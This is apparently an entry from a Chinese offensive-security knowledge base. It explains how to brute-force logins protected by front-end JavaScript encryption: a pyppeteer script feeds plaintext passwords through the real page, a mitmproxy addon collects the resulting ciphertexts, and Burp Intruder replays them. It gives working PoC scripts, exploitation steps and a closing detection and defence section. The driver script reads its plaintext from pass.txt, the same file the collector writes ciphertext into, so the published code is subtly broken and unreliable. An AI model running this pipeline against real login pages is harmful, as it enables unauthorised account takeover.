---
id: web-generic-auth-frontend-js-encrypt-dict-collector-bruteforce
title: 浏览器采集器 + mitmproxy 离线生成前端 JS 加密密文字典：pyppeteer 模拟明文输入供 Burp 高速登录爆破
type: scenario
domain: web
path: web/generic/auth
technique: browser-collector-js-encrypt-dictionary-bruteforce
tags:
- web
- auth
- brute-force
- javascript-encryption
- pyppeteer
- mitmproxy
- burp
- des
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V968
  verified_at: '2026-11-20T14:52:18+08:00'
  notes: 已对照原文全文与 11 张图片核对：pyppeteer(代理 127.0.0.1:8080)→mitmproxy request 钩子按 & 拆分提取 password 密文写 pass.txt→Burp 密文字典爆破，两段式流程与原文一致；方案 A des.js strEnc 本地加密页一致；img/10 确有 Target closed 与 Navigation Timeout Exceeded 报错，卡片已注明实际使用需调整等待与选择器；dedup 相对 selenium 逐口令登录卡判 related（离线字典+请求级并发 vs 逐口令浏览器直接判成功），force 理由成立；无 CVE/组件版本。未验证点：本库未复跑 PoC，原文未给出密码字典实际命中结果。
url: /docs/web/generic/auth/web-generic-auth-frontend-js-encrypt-dict-collector-bruteforce/
draft: false
kb_aliases:
- 采集器绕过 js 加密爆破
- pyppeteer mitmproxy 密文字典
- 前端加密口令离线字典生成
- 浏览器自动化采集加密密码
- des.js strEnc 批量加密字典
---

## 一句话结论

当登录表单由前端 JS 对账号/口令加密后提交、且加密逻辑经过混淆难以在本地复刻时，可以用 pyppeteer 驱动真实浏览器把明文口令字典逐条填入登录框并提交，让页面自身的加密函数算出密文，同时用 mitmproxy 作浏览器正向代理截获每个请求并从 body 中提取加密后的 password 字段，一次性把整份明文口令字典转换为密文字典；随后脱离浏览器，用 Burp Intruder 直接以密文并发爆破登录接口，兼顾了「不必读懂加密算法」与「请求级速度」。

## 原理

- 前端 JS 加密的登录页，服务端只接受由页面内加密函数产出的密文字段（如 DES 的 `strEnc(password,'1','2','3')`）；Burp 直接改明文口令重放，密文与口令不匹配，服务端解密失败，常规爆破失效。
- 浏览器就是现成的加密预言机：只要在页面里输入明文并触发提交，页面 JS 会按它自己的逻辑（DES/AES/RSA、随机 key、混淆代码均可）生成合法密文。攻击者无需逆向算法本身。
- 两段式设计的核心是把「加密（慢、必须有浏览器）」和「爆破（快、可并发）」解耦：pyppeteer 每条口令只负责一次「输入→提交」，mitmproxy 在代理层从 POST body 中截取 `password=...` 的密文写入文件，跑完字典即得到「明文→密文」对照的密文字典；之后 Burp 直接用密文字典打登录接口，不再受浏览器渲染速度限制，可并发、可配线程与重试。
- 采集能成立还依赖：登录请求为普通表单编码（便于按 `&` 与 `=` 拆分提取字段）；每次提交都会执行加密函数产生新密文（若加密含随机盐，则每次密文不同，但只要服务端按当次请求解密即可，密文仍可用）；登录接口无账号锁定与强风控。
- 对照的传统方案是本地复刻加密函数：把目标的 des.js 等加密库拷下来，用浏览器或 Node 对字典批量加密。两者等价，区别在于复刻方案要求能读懂并正确调用加密函数，采集器方案则完全黑盒。

## 触发条件

- 登录请求中的口令（可能还有用户名、验证码）字段在前端 JS 中被加密后提交，直接重放/改包无法通过校验。
- 加密逻辑被混淆、依赖页面运行时环境（随机 key、环境检测、webpack 闭包），短时间难以在本地还原。
- 可在真实浏览器中稳定定位用户名/口令/提交按钮元素，且登录页允许无验证码或验证码可固定/可控，否则每条口令无法独立采集。
- 登录接口没有账号锁定、指数退避、IP 限速或强行为风控（爆破阶段依赖这一点）。
- 目标为普通 http(s) 表单登录，便于 mitmproxy 在请求生命周期中读取 body。

## 利用步骤

1. 抓包确认登录请求形态：账号、口令、验证码字段是否均被加密，请求是 `application/x-www-form-urlencoded` 还是 JSON。
2. 方案 A（可读加密逻辑时）：在页面源码中找到加密函数（如 `des.js` 的 `strEnc`），把该 js 拷出，写一个本地 HTML 引入它，把字典以 JS 数组形式拼进去，循环调用加密函数并把结果 `document.write` 出来，复制即为密文字典。
3. 方案 B（采集器，逻辑不可读时）：
   a. 启动 mitmproxy 脚本：在 `request(flow)` 钩子里取请求文本，按 `&` 拆分参数，找到含 `password` 的键值对，取等号后的密文追加写入 `pass.txt`；
   b. 用 `mitmweb -s <脚本>` 启动，代理监听 8080；
   c. 写 pyppeteer 脚本：以 `--proxy-server=127.0.0.1:8080` 与 `ignoreHTTPSErrors` 启动，打开登录页，逐行读取明文字典，填入用户名/口令（如有验证码固定填占位或对接识别），点击提交，短等待后关闭页面；
   d. 跑完字典后 `pass.txt` 中即按顺序记录了每条口令对应的密文（需注意关页/网络抖动造成的缺失，可加入延迟或重试对齐条数）。
4. 用 Burp Intruder：将登录请求中 password 字段设为 payload 位置，加载 `pass.txt` 作为字典，按正常流程并发爆破，依响应长度/状态/跳转判读命中。
5. 命中后人工登录复核，并评估后台高价值功能。

## PoC

mitmproxy 采集脚本（`gather.py`）：

```python
from mitmproxy import ctx

class Recorder:
    def request(self, flow):
        text = flow.request.get_text()
        for pair in text.split("&"):
            if "password" in pair:
                value = pair.split("=", 1)[1]
                with open("pass.txt", "a") as f:
                    f.write(value + "\n")

addons = [Recorder()]
```

启动：`mitmweb -s gather.py`（代理 8080，Web 界面 8081）。

pyppeteer 驱动脚本（`proxier.py`，节选核心）：

```python
import asyncio
from pyppeteer import launch

async def main():
    url = "https://target/login.htm"
    for password in open("pass.txt"):
        browser = await launch({
            "headless": False,
            "args": ["--no-sandbox", "--ignore-certificate-errors",
                     "--proxy-server=127.0.0.1:8080"],
            "ignoreHTTPSErrors": True,
        })
        page = await browser.newPage()
        await page.setJavaScriptEnabled(enabled=True)
        await page.goto(url)
        await page.type("input[id=username]", "test")
        await page.type("input[id=password]", password.strip())
        await page.type("input[id=code]", "0000")
        await page.click('button[type="submit"]')
        await page.waitFor(1000)
        await page.close()
        await browser.close()

asyncio.get_event_loop().run_until_complete(main())
```

本地复刻加密的字典生成页（方案 A，以 DES `strEnc` 为例）：

```html
<script src="./des.js"></script>
<script>
let arr = ["123456", "admin", "password"]; // 由 Python 从字典文件生成 JS 数组粘贴于此
let out = "";
for (let i = 0; i < arr.length; i++) {
    out += strEnc(arr[i] + "", "1", "2", "3") + "\n";
}
document.write("<pre>" + out + "</pre>");
</script>
```

无 PoC 的部分：原文的 pyppeteer 截图里出现过 Target closed 报错，实际使用时需按目标调整等待时间和元素选择器。

## 变体与关联

- 变体：Playwright/Puppeteer/Selenium 等任何能驱动真实浏览器的库替换 pyppeteer；mitmproxy 也可换成浏览器插件、DevTools 协议监听或 JS hook 上报。
- 变体（方案 A 的工程化）：读懂加密后用 Python/Node 本地复刻，直接对字典批量加密，速度最快，见 [[web-generic-auth-hybrid-rsa-aes-login-bruteforce]]。
- 关联：Selenium 逐口令走浏览器登录的同类思路见 [[web-generic-auth-selenium-browser-automation-login-bruteforce]]；浏览器断点 + JsRpc + mitmproxy 实时加签方案见 [[web-generic-auth-jsrpc-mitmproxy-signature-header-injection]]。
- 边界：加密中混入一次性挑战码（captcha 参与签名）时，密文不能跨请求复用，采集器方案退化为实时加签方案；有验证码且与会话绑定时，采集阶段需同时处理验证码；账号锁定/限速会直接阻断爆破阶段。

## 检测与防御

- 防御：服务端按账号+IP+设备指纹限速、失败计数、指数退避与临时锁定；口令字段加密之外叠加一次性挑战码/时间戳/签名参与校验，让采集出的密文无法跨请求复用；引入行为验证码与 MFA。
- 检测：同一来源短时间内大量登录请求携带同一用户名、密文字段熵高但逐个不同、请求节奏呈机械化固定间隔（浏览器采集阶段）与高并发（Burp 阶段）两段式特征；同 IP 先出现大量「页面加载+单次提交」序列随后转为纯请求式爆破。
- 认识边界：前端可逆加密不是认证强度，任何人都能让浏览器替自己加密；真正有效的是服务端一次一密的挑战响应、风控与强口令策略。
